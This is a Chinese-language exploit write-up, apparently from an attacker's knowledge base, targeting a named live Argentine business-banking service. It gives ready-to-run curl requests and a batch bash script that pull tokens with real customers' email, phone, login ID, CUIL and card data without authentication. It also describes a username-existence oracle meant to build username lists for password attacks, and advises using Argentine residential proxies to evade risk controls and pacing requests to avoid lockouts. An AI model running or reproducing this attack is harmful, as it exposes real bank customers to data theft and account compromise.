# bee3（Banca Empresa 3.0）POST /sfa-bee/rest-api/sfa/alias —— 未授权签发客户 SFA 令牌 + 明文 PII 泄露

## 0. 一句话

无需任何认证头/Cookie，按 (企业 CUIT, 自然人 CUIL, alias) 三分量即可判定 alias 是否为该企业网银用户；
命中返回 200/`codigoResultado=00` 并直接签发一枚 HS512 的 `sfaToken`，其 payload 含该真实客户的
**明文邮箱、手机、登录 ID、CUIL、加密卡号**等。同一端点还能为 `CAMBIO_EMAIL` / `CAMBIO_CELULAR`
改绑类交易签发令牌。配套 `/usuario/sesion` 的 `exception-cause` 可无认证判定用户名是否存在。

- 影响面：未授权 PII 泄露（high）+ 用户枚举 + 为改绑写面预先签发 SFA 令牌
- 实测：95 条候选矩阵 → 92×406/05、3×200/00；3 个命中的邮箱/手机与独立采集的客户基座逐字吻合

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 能出到 bee3 域名；**出口必须是阿根廷 IP**（住宅最佳，非 AR 常见超时/风控页，不是 00/05） |
| 凭据 | **不需要** —— 不带 Authorization、不带 Cookie、不带任何 token |
| 已知量 | 企业 CUIT（公开可查）；某自然人 CUIL（由 DNI 可推，注意 mod-11 校验位）；一个待验证 alias 猜测 |
| 工具 | curl / python3 urllib 均可 |
| 注意 | 有本机代理时必须 `--noproxy '*'`（urllib 用 `ProxyHandler({})`），否则代理页会造出假 200 |

协议头（前端 bundle 还原出来的正常形态，缺了通常不影响，但带上最稳）：

```
Content-Type: application/json
Accept: application/json
X-Client-Version: 1.0.18
X-BeeRequest-ID: <uuid4>
```

`contexto` 为租户/业务上下文，本例 `bmv`（Banco Mas Ventas 租户）。

## 2. 端点与请求体

```
POST /sfa-bee/rest-api/sfa/alias
{
  "alias": "<候选>",
  "contexto": "bmv",
  "cuit": "<11位企业CUIT>",
  "cuil": "<11位自然人CUIL>",
  "transacciones": ["RECUPERO_CLAVE" | "CAMBIO_EMAIL" | "CAMBIO_CELULAR"],
  "canal": "BEE"
}
```

## 3. 三步复现

### 3.1 第 0 步：先确认 (CUIT,CUIL) 配对存在（可选但有价值）

```
POST /usuarios-bee/rest-api/usuario
{"contexto":"bmv","cuit":"<CUIT_EMPRESA>","cuil":"<CUIL>"}
```

- 200 `{"codigoResultado":"00","descripcionResultado":"OK"}` ⇒ 该自然人确为该企业 bee3 用户
- 406 `{"codigoResultado":"05"}` + `exception-cause: ar.com.redlink.bee.dao.exception.UsuarioInexistenteException` ⇒ 不存在/不匹配

（该端点契约与批量用法详见 kb:bee3-usuarios-rest-api-usuario-unauth-user-existence-oracle，本步只是给下面做配对的 ground truth。）

### 3.2 第 1 步：alias 判别 + 令牌/PII（核心）

```bash
curl -sS -i --noproxy '*' -x http://<AR_PROXY> \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H 'X-Client-Version: 1.0.18' -H "X-BeeRequest-ID: $(uuidgen)" \
  --data '{"alias":"<ALIAS>","contexto":"bmv","cuit":"<CUIT_EMPRESA>","cuil":"<CUIL>","transacciones":["RECUPERO_CLAVE"],"canal":"BEE"}' \
  https://bee3.redlink.com.ar/sfa-bee/rest-api/sfa/alias
```

命中回显（脱敏）：

```
HTTP/1.1 200 OK
{"codigoResultado":"00",
 "descripcionResultado":"OK",
 "sfaToken":"eyJ0eXAiOiJCRUUiLCJhbGciOiJIUzUxMiJ9...",
 "sfaDisponible":{"codigo":"OTP_SOFT_TOKEN","bloqueado":false}}
```

未命中回显：

```
HTTP/1.1 406 Not Acceptable
exception-cause: ar.com.redlink.bee.dao.exception.UsuarioInexistenteException

{"codigoResultado":"05"}
```

要点：

- `exception-cause` 回显真实 DAO 异常类，说明 05 不是参数校验失败，而是“查了库没这个人”，差分可信。
- 命中比例天然很低（实测 95 发 3 中），必须做**同配对、同 body、只换 alias** 的阴性对照，才能把 05 解释为“alias 不存在”而不是“配对错”。

### 3.3 令牌 payload（实测字段）

```json
{
  "EMAIL": "<REDACTED_EMAIL>",
  "TELEFONO": "<REDACTED_PHONE>",
  "CUIT_EMPRESA": "<REDACTED_CUIT>",
  "NUMERO_INSCRIPCION": "<REDACTED_CUIL>",
  "USUARIO_LOGIN_ID": "<REDACTED>",
  "USUARIO_SFA_ID": "<REDACTED>",
  "TARJETA_ENC": "<REDACTED>",
  "PRODUCTO": "...",
  "BCO_COD": "903",
  "TRANSACCIONES": ["RECUPERO_CLAVE"],
  "OTP_VALIDADO": false,
  "AUTORIZADO": false,
  "iss": "BEE3-BACKEND",
  "aud": "BEE3-BACKEND"
}
```

- 算法 `HS512`（`typ: BEE`），签名不公开，但 payload 是明文 base64url，**不需要验签即可读**。
- 三条独立命中的邮箱与本地独立采集的客户基座逐字一致，且这些邮箱**不在请求体里**，排除服务端回显伪造。
- 命中 alias 本身即真实登录用户名（见 3.5）。

解析（只读 payload）：

```python
import base64, json
t = "<sfaToken>"
p = t.split(".")[1]; p += "=" * (-len(p) % 4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)), ensure_ascii=False, indent=2))
```

### 3.4 为改绑类交易签令牌

同配对、同 alias，仅改 `transacciones`：

```
["CAMBIO_EMAIL"]   → 200/00 + sfaToken（payload TRANSACCIONES=["CAMBIO_EMAIL"]）
["CAMBIO_CELULAR"] → 200/00 + sfaToken
```

这意味着“改绑邮箱/手机”交易的 SFA 令牌前置可以**完全匿名**取得。

但**边界必须写清**：该 token 是预认证态（`OTP_VALIDADO=false`、`AUTORIZADO=false`），单独打写接口过不去：

```
POST /usuarios-bee/rest-api/usuario/clave/recupero
SFA-Authorization: <上面的 sfaToken>
{"contexto":"bmv","alias":"<ALIAS>","cuit":"<CUIT>","cuil":"<CUIL>","plataforma":"ZZZ","canal":"ZZZ"}
→ 406 {"codigoResultado":"09"} + AuthorizationException（"Su sesión esta vencida"）
```

不带 `SFA-Authorization`、不带 `password` 时同形。说明 SFA 闸在参数校验之前就 fail-closed，
本次全程**零写入**。所以本条应定性为“未授权令牌签发 + PII 泄露 + 写面前置”，不要夸大成“已可改绑”。

### 3.5 配套：用户名存在性 oracle

```
POST /usuarios-bee/rest-api/usuario/sesion
{
  "contexto":"bmv",
  "usuario":"<ALIAS 或候选用户名>",
  "password":"<故意错误口令>",
  "canal":"BEE",
  "plataforma":"WEB",
  "matarSesion":false,
  "dispositivo":"<32位hex>",
  "csid":"<uuid4>"
}
```

| 回显 | 含义 |
|---|---|
| 406/05 + `exception-cause: ...PasswordInvalidaException` | **用户名存在**，只是口令错 |
| 406/05 + `exception-cause: ar.com.redlink.bee.dao.exception.UsuarioInexistenteException` | 用户名不存在 |

实测 3 个 `/sfa/alias` 命中 alias 全部返回 `PasswordInvalidaException`，即它们就是真实登录名（口令未知）。
这条链路的价值：把“能过 alias 校验的字符串”直接升级成“可用于在线口令攻击的用户名清单”。

## 4. 批量矩阵脚本（脱敏骨架）

```bash
#!/usr/bin/env bash
# pairs.txt: 每行 "CUIT,CUIL"   aliases.txt: 每行一个候选
HOST=https://bee3.redlink.com.ar
EP=$HOST/sfa-bee/rest-api/sfa/alias
PROXY=http://<AR_PROXY>

while IFS=, read -r cuit cuil; do
  [ -z "$cuit" ] && continue
  while read -r a; do
    [ -z "$a" ] && continue
    body=$(printf '{"alias":"%s","contexto":"bmv","cuit":"%s","cuil":"%s","transacciones":["RECUPERO_CLAVE"],"canal":"BEE"}' "$a" "$cuit" "$cuil")
    resp=$(curl -sS -m 25 --noproxy '*' -x "$PROXY" \
      -H 'Content-Type: application/json' -H 'Accept: application/json' \
      -H 'X-Client-Version: 1.0.18' -H "X-BeeRequest-ID: $(uuidgen)" \
      --data "$body" "$EP" 2>/dev/null)
    code=$(printf '%s' "$resp" | sed -n 's/.*"codigoResultado":"\([0-9]*\)".*/\1/p')
    echo "$cuit,$cuil,$a,${code:-ERR}"
    sleep 2
  done < aliases.txt
done < pairs.txt
```

判读：`00` = 命中（同时留意 body 里的 `sfaToken`，立即保存并解析）；`05` = 该 alias 不属于该配对；`ERR` = 网络/风控，不能算不存在。

## 5. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 超时、非标准报文、HTML 风控页 | 出口不是阿根廷 IP。换 AR 住宅出口，并 `--noproxy '*'` |
| 全部 406/05 | ① CUIT/CUIL mod-11 校验位错（与“不存在”同码，先本地验位）；② 配对不是真实在册用户，先用 3.1 验证；③ alias 方向不对（要试真实登录名形态，如 名字+数字） |
| 500 NullPointerException | 缺字段（老版本缺 alias 就会 NPE），补齐 JSON 契约 |
| 拿到 token 但写接口 09/AuthorizationException | 正常：预认证令牌未过 OTP，SFA 闸 fail-closed；不要据此判“利用成功” |
| 本机有代理时出现奇怪 200 空页 | 代理 fake-ip / 拦截页，禁用代理后重试 |
| 批量把账号打锁 | 只打 `/alias` 与 `/sesion` 单发探测；`/sesion` 用故意错误口令会累计失败，按目标策略控制频率（≥2s、单账号少量） |

## 6. 与相邻条目的边界

- kb `bee3-usuarios-rest-api-usuario-unauth-user-existence-oracle`：`/usuarios-bee/rest-api/usuario` 只回答“配对是否存在”，**不返回 PII、不签令牌**；本条才是 PII/令牌面。
- kb `bee3-银行侧无-usuario-真源...`（negative）：说明银行侧载体（ATEPWA abonado / hb3 alias）都不是 bee3 usuario；本条证明 bee3 的 alias 只能从**真实用户名**方向命中，不能从银行侧猜。
- 本条与具体客户数据解耦：换目标时只需替换 `contexto`（租户）、CUIT/CUIL 与 alias 候选。